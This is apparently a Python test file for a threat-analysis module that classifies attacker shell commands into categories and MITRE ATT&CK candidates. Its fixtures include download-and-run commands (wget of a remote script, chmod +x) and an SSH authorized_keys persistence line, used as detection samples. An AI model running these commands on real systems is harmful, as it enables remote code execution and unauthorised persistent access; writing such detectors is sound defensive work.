from datetime import UTC, datetime

from intelligence.mitre.catalog import CuratedCatalog
from intelligence.threat.analyzer import EvidenceEvent, analyze_session
from intelligence.threat.rules import classify_command


def test_rules_match_expected_categories():
    assert "download_execution" in classify_command("wget http://x/y.sh").categories
    assert "persistence" in classify_command("echo key >> ~/.ssh/authorized_keys").categories
    assert classify_command("ls").categories == ["reconnaissance"]
    assert classify_command("echo hello").techniques == []


def _ev(t, **kw):
    return EvidenceEvent(event_id=str(t), event_type=kw.pop("event_type", "command_input"),
                         occurred_at=datetime(2026, 1, 1, 0, 0, t, tzinfo=UTC).isoformat(), **kw)


def test_analysis_separates_observed_and_inferred_and_only_candidates():
    events = [_ev(1, event_type="login_success", username="root"), _ev(2, command="uname -a"),
              _ev(3, command="wget http://198.51.100.1/x.sh"), _ev(4, command="chmod +x x.sh")]
    a = analyze_session(events, CuratedCatalog())
    assert a.observed["command_count"] == 3 and a.observed["login_success"] == 1
    assert a.risk["method"] == "heuristic-v1"
    ids = {c["technique_id"] for c in a.mitre_candidates}
    assert ids and all(CuratedCatalog().get(i) for i in ids)


def test_empty_session_is_low_and_no_mitre():
    a = analyze_session([_ev(1, event_type="session_connect")], CuratedCatalog())
    assert a.mitre_candidates == []
    assert a.risk["score"] <= 10
